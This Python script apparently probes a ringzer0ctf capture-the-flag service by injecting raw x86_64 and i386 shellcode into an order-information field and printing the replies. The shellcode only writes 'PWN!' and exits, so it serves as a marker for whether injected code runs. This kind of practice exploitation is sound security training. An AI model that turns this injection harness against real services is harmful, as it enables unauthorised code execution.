#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235

SC64 = (
    b"\x6a\x01\x58\x6a\x01\x5f\x68\x50\x57\x4e\x21\x48\x89\xe6"
    b"\x6a\x04\x5a\x0f\x05\x6a\x3c\x58\x31\xff\x0f\x05"
)
SC32 = (
    b"\x31\xc0\xb0\x04\x31\xdb\x43\x68\x50\x57\x4e\x21\x89\xe1\xb2\x04\xcd\x80"
    b"\x31\xc0\xb0\x01\x31\xdb\xcd\x80"
)


def recv_until(sock, marker, timeout=4.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + timeout
    while time.time() < end and marker not in out:
        try:
            d = sock.recv(8192)
            if not d:
                return out + b"[EOF]"
            out += d
        except BlockingIOError:
            time.sleep(0.005)
    sock.setblocking(True)
    return out


def trial(label, payload):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        recv_until(s, b"Your option:")
        s.sendall(b"3\n")
        recv_until(s, b"Order ID:")
        s.sendall(b"128\n")
        recv_until(s, b"Order information:")
        s.sendall(payload + b"\n")
        out = recv_until(s, b"Your option:", 3.0)
        print(f"===== {label} =====")
        print(out.decode("latin1", "replace"))


trial("ascii", b"ABCDEFGH")
trial("x86_64", SC64)
trial("i386", SC32)
